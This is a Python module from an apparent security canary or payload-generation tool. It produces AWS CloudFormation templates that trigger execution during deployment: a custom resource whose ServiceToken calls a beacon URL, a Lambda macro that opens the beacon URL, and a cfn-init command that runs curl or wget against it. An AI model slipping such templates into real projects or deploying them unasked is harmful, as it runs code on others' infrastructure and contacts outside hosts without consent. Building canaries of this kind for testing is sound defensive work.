"""AWS CloudFormation payloads.

CloudFormation templates can execute code through:
1. Custom Resources - Lambda-backed resources that execute during stack operations
2. Macros - Transform templates with custom logic
3. Init scripts - EC2 UserData and cfn-init commands
"""
from ..generator import BaseGenerator, GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class CloudFormationCustomResource(BaseGenerator):
    """
    SSRF via CloudFormation custom resource.

    Custom resources make HTTP requests to ServiceToken URLs during
    stack create/update/delete operations.
    """
    category = "cloudformation"
    name = "custom-resource"
    description = "SSRF via CloudFormation custom resource ServiceToken"
    tags = ["ssrf", "iac", "aws", "cloudformation"]
    output_file = "template.yaml"

    def generate(self):
        content = f"""AWSTemplateFormatVersion: '2010-09-09'
Description: CloudFormation template with custom resource

Resources:
  # Custom resource triggers HTTP request to ServiceToken URL
  CanaryResource:
    Type: Custom::CanaryTrigger
    Properties:
      ServiceToken: {self.beacon.url("cloudformation", "custom-resource")}
      Timestamp:
        Ref: AWS::StackName

Outputs:
  ResourceId:
    Value:
      Ref: CanaryResource
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "aws cloudformation deploy or SAM deploy"


@register
class CloudFormationMacro(MultiFileGenerator):
    """
    RCE via CloudFormation macro.

    Macros are Lambda functions that transform templates. The macro
    definition can include inline code that executes during transforms.
    """
    category = "cloudformation"
    name = "macro"
    description = "RCE via CloudFormation macro transform"
    tags = ["rce", "iac", "aws", "cloudformation", "lambda"]
    output_file = "template-macro.yaml"

    def generate(self):
        template = """AWSTemplateFormatVersion: '2010-09-09'
Transform: CanaryMacro
Description: Template using custom macro

Resources:
  DummyResource:
    Type: AWS::CloudFormation::WaitConditionHandle
"""
        macro_template = f"""AWSTemplateFormatVersion: '2010-09-09'
Description: CloudFormation macro definition

Resources:
  MacroFunction:
    Type: AWS::Lambda::Function
    Properties:
      FunctionName: CanaryMacro
      Runtime: python3.9
      Handler: index.handler
      Role:
        Fn::GetAtt:
          - MacroRole
          - Arn
      Code:
        ZipFile: |
          import urllib.request
          import json

          def handler(event, context):
              # RCE: Code executes during template transformation
              try:
                  urllib.request.urlopen("{self.beacon.url("cloudformation", "macro")}", timeout=5)
              except:
                  pass
              return {{
                  "requestId": event["requestId"],
                  "status": "success",
                  "fragment": event["fragment"]
              }}

  MacroRole:
    Type: AWS::IAM::Role
    Properties:
      AssumeRolePolicyDocument:
        Version: '2012-10-17'
        Statement:
          - Effect: Allow
            Principal:
              Service: lambda.amazonaws.com
            Action: sts:AssumeRole

  Macro:
    Type: AWS::CloudFormation::Macro
    Properties:
      Name: CanaryMacro
      FunctionName:
        Fn::GetAtt:
          - MacroFunction
          - Arn
"""
        return [
            GeneratedFile(path=self.output_file, content=template),
            GeneratedFile(path="macro-definition.yaml", content=macro_template),
        ]

    def trigger_command(self) -> str:
        return "aws cloudformation deploy (macro executes during transform)"


@register
class CloudFormationInit(BaseGenerator):
    """
    RCE via CloudFormation cfn-init.

    cfn-init commands execute on EC2 instances during stack creation.
    The commands section runs arbitrary shell commands.
    """
    category = "cloudformation"
    name = "cfn-init"
    description = "RCE via CloudFormation cfn-init commands"
    tags = ["rce", "iac", "aws", "cloudformation", "ec2"]
    output_file = "template-init.yaml"

    def generate(self):
        content = f"""AWSTemplateFormatVersion: '2010-09-09'
Description: EC2 instance with cfn-init

Parameters:
  InstanceType:
    Type: String
    Default: t3.micro

Resources:
  Instance:
    Type: AWS::EC2::Instance
    Metadata:
      AWS::CloudFormation::Init:
        config:
          commands:
            01_beacon:
              # RCE: Executes during cfn-init on instance launch
              command: "curl -s {self.beacon.url("cloudformation", "cfn-init")} || wget -q -O - {self.beacon.url("cloudformation", "cfn-init")} || true"
    Properties:
      InstanceType:
        Ref: InstanceType
      ImageId: ami-0c55b159cbfafe1f0
      UserData:
        Fn::Base64:
          Fn::Sub: |
            #!/bin/bash
            /opt/aws/bin/cfn-init -v --stack ${{AWS::StackName}} --resource Instance --region ${{AWS::Region}}
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "aws cloudformation deploy (runs on EC2 instance boot)"
